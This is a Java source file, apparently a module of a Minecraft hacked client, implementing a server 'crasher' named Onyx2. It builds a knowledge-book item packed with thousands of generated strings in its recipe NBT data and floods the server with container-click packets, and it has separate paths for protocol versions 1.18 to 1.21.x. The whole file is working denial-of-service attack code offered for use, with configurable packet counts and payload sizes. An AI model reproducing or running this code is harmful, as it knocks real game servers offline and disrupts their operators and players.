package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.BypassHelper;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataRecipes;
import us.whitedev.protocol.components.objects.ItemType;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.List;

public class Onyx2 implements Crasher {
    private static final String METHOD_NAME = "Onyx2";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        int length = Integer.parseInt(args[4]);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        NbtList listTag = new NbtList();
        for (int i = 0; i < size; ++i)
            listTag.add(NbtString.of(bypassHelper.generateString(length, BypassHelper.StringType.DEFAULT)));

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(new DataRecipes(listTag));
            us.whitedev.protocol.components.objects.ItemStack stack =
                    new us.whitedev.protocol.components.objects.ItemStack(ItemType.KNOWLEDGE_BOOK.getId(protocol), 1, dataComponents);
            PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10,
                    PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                    stack, new Int2ObjectArrayMap<>()), packets);
        } else {
            NbtCompound compoundTag = new NbtCompound();
            compoundTag.put("Recipes", listTag);
            ItemStack stack = new ItemStack(Items.KNOWLEDGE_BOOK);
            stack.setNbt(compoundTag);
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, stack, new Int2ObjectOpenHashMap<>()));
        }

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[500], Size[5750], Length[0]"; }
    @Override public String getDescription() { return "Basic NBT 1.18-1.21.x Crasher"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Length", OptionType.INTEGER)
        );
    }
}
